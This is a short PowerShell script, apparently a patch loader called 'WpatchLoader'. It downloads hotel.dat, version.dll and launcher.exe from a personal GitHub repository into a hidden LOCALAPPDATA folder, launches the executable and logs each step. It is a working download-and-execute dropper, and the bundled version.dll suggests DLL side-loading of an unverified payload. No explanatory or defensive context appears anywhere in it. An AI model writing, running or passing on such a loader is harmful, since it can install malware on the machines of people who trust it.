$ErrorActionPreference = "Stop"

$cacheDir = Join-Path $env:LOCALAPPDATA "WpatchLoader"
$logFile  = Join-Path $cacheDir "hh.log"

function Log([string]$msg) {
    Add-Content -Path $logFile -Value ("[{0}] {1}" -f (Get-Date -Format "HH:mm:ss"), $msg)
}

try {
    if (-not (Test-Path $cacheDir)) {
        New-Item -ItemType Directory -Path $cacheDir -Force | Out-Null
        Log "Created $cacheDir"
    } else {
        Log "Cache exists: $cacheDir"
    }

    $base  = "https://raw.githubusercontent.com/AndreiNesch/my/main/"
    $files = @("hotel.dat", "version.dll", "launcher.exe")

    $wc = New-Object System.Net.WebClient
    foreach ($f in $files) {
        $dst = Join-Path $cacheDir $f
        try {
            $wc.DownloadFile($base + $f, $dst)
            Log ("Downloaded {0} ({1} bytes)" -f $f, (Get-Item $dst).Length)
        } catch {
            Log ("FAIL download {0}: {1}" -f $f, $_.Exception.Message)
        }
    }
    $wc.Dispose()

    $exe = Join-Path $cacheDir "launcher.exe"
    if (-not (Test-Path $exe)) {
        Log "launcher.exe not found at $exe"
        exit 1
    }

    Log "Starting: $exe (WorkDir: $cacheDir)"
    $p = Start-Process -FilePath $exe -WorkingDirectory $cacheDir -PassThru
    Log ("Start-Process returned PID={0}" -f $p.Id)

} catch {
    Log ("ERROR: {0}" -f $_.Exception.Message)
    Log ("Stack: {0}" -f $_.ScriptStackTrace)
}